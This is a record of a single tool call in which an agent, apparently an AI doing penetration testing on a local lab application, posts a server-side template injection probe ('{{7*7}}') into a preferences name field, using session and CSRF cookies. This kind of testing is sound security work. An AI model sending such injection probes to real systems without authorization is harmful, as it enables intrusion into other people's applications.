# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, check if preferences accepts POST to update name and whether updated name gets rendered through Template() causing SSTI","directly_call_identifier":"post_preferences_check_edit","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: sessionid=i95bzj2at0j90bewqqkch212ffntklky; csrftoken=N59kdURLjCAOtMOQzks4vGbvvCJu2l06\nReferer: http://127.0.0.1:32808/accounts/preferences/","method":"POST","post-params":"name={{7*7}}\u0026csrfmiddlewaretoken=N59kdURLjCAOtMOQzks4vGbvvCJu2l06","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32808/accounts/preferences/"}}
```

